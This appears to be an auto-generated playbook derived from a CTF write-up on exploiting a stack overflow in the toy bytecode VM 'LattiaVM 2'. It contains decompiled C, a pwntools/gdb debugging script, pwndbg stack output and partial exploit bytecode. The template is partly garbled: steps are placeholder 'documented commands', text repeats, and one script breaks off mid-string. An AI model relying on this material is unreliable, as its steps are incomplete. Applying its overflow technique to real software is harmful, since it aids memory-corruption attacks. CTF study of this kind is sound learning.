# LattiaVM 2

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-61A5323E0F07B2AB`
> Repository: L3AK-TEAM/L3akCTF2026-public
> Original path: pwn/lattia-vm-2/solution/README.md
> Source: https://github.com/L3AK-TEAM/L3akCTF2026-public/blob/ef5544013db8fd89ad49bac55544f9c0ad12d755/pwn/lattia-vm-2/solution/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** L 3 AkCTF 2026 Public
**Difficulty:** 

## Description

Good news: the VM received an update. The patch notes contain one item: longer programs. Go send the author a thank-you message.

## Concept

Good news: the VM received an update. The patch notes contain one item: longer programs. Go send the author a thank-you message.

## Objective

Reproduce the documented solution for LattiaVM 2 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python, pwntools, gdb, file, ghidra, docker

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```c
#define MAX_HEX 513

int main(void)
{
    char buf[MAX_HEX + 1];

    puts("Welcome to LattiaVM!");

    printf("Input hex-encoded bytecode (no more than 512 hex chars):\n");
    fflush(stdout);

    // ...
}
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```c
// NOTE 1: all the executable addresses have changed
004011a9    int32_t main(int32_t argc, char** argv, char** envp)

004011a9    {
004011a9        int32_t argc_1 = argc;
004011c1        void* fsbase;
004011c1        int64_t rax = *(uint64_t*)((char*)fsbase + 0x28);
                // NOTE 2: no argument count check
004011e1        uint64_t inputStrLen = strlen(argv[1]);
004011e1
                // NOTE 3: input hex now accepts 512 characters,
                // which translates to 256 bytes of code.
004011f8        if (inputStrLen > 0x200)
004011f8        {
0040121a            puts("\x1b[0;31mInput too long.\x1b[0;37m");
0040120e            exit(1);
0040120e            /* no return */
004011f8        }
004011f8
0040121a        uint32_t bytecodeLen = (int32_t)(inputStrLen >> 1);
                // NOTE 4: bytecode is no longer stored in a global variable.
                // it is now stored in a separate memory allocation.
00401228        uint8_t* bytecode = malloc((int64_t)bytecodeLen);
00401256        decodeHexStr(argv[1], inputStrLen, bytecode);
00401265        puts("Executing...");
00401284        int32_t data[0x101];
00401284        runVM(&data, bytecode, (int64_t)bytecodeLen);
00401293        puts("Goodbye!");
004012a2        fflush(stdout);
004012b0        *(uint64_t*)((char*)fsbase + 0x28);
004012b0
004012b9        if (rax == *(uint64_t*)((char*)fsbase + 0x28))
004012c1            return 0;
004012c1
004012bb        __stack_chk_fail();
004012bb        /* no return */
004011a9    }
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** """
debug.py: LattiaVM 2 Debugger
place this file next to `lattia-vm-patched`

Usage:

# run locally
python3 debug.py
# run in docker
python3 debug.py DOCKER
# run on remote
python3 debug.py REMOTE

# debug, visualize step-by-step
python3 debug.py GDB
# debug, skip iterations until stack pointer hits 256
python3 debug.py GDB OVERFLOW
# debug, skip iterations until opcode 0x0d ("HALT") is hit
python3 debug.py GDB HALT
# debug, enable ASLR (works with or without OVERFLOW/HALT)
python3 debug.py GDB ASLR
"""

from pwn import *

# TODO: put more bytecode in here
bytecode = """
00 42
0a
0d
"""
bytecode = ''.join(bytecode.split())

print(bytecode)

skip_value = 2 if args.HALT else 1 if args.OVERFLOW else 0
gdbscript = f'set $SKIP = {skip_value}' + r"""
set gdb-workaround-stop-event enabled
set $codestr = *(char**)($rsp+0x10)
set $codeptr = "                                                                                                                                                                                                                                                              "
set $opcodes = "PUSH\0POP \0ADD \0SUB \0MUL \0DIV \0JMP \0JNE \0JE  \0JG  \0PRNT\0DUP \0SWAP\0HALT

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```bash
python3 debug.py GDB HALT
# continue until VM finishes and we're back in main
pwndbg> c
pwndbg> c
pwndbg> c
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```bash
─────────────────────────────────────────────[ STACK ]─────────────────────────────────────────────
00:0000│ rsp 0x7fffffffd440 —▸ 0x7fffffffd988 —▸ 0x7fffffffdd7c ◂— './lattia-vm-patched'
01:0008│-428 0x7fffffffd448 ◂— 0x2f7fd234b
02:0010│-420 0x7fffffffd450 ◂— 8
03:0018│-418 0x7fffffffd458 —▸ 0x55555555c310 ◂— 0xd0a4200 # pointer to bytecode
04:0020│-410 0x7fffffffd460 ◂— 0x42 /* 'B' */ # VM stack
05:0028│-408 0x7fffffffd468 ◂— 0
... ↓        2 skipped
───────────────────────────────────────────[ BACKTRACE ]───────────────────────────────────────────
 ► 0   0x555555555293 None # address of the breakpoint at `puts("Goodbye!")`
   1   0x7ffff7df2f75 None
   2   0x7ffff7df3027 __libc_start_main+135
   3   0x5555555550e1 None
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```py
bytecode = """
00 17
00 01 0c 01 03
    0b 0b 0b 0b
    0b 0b 0b 0b
    0b 0b 0b
0b 00 00 07 02
00 86 0b 02
0b 0b

0d
"""
```

## Source

- Repository: `L3AK-TEAM/L3akCTF2026-public`
- Path: `pwn/lattia-vm-2/solution/README.md`
- Commit: `ef5544013db8fd89ad49bac55544f9c0ad12d755`
- URL: https://github.com/L3AK-TEAM/L3akCTF2026-public/blob/ef5544013db8fd89ad49bac55544f9c0ad12d755/pwn/lattia-vm-2/solution/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
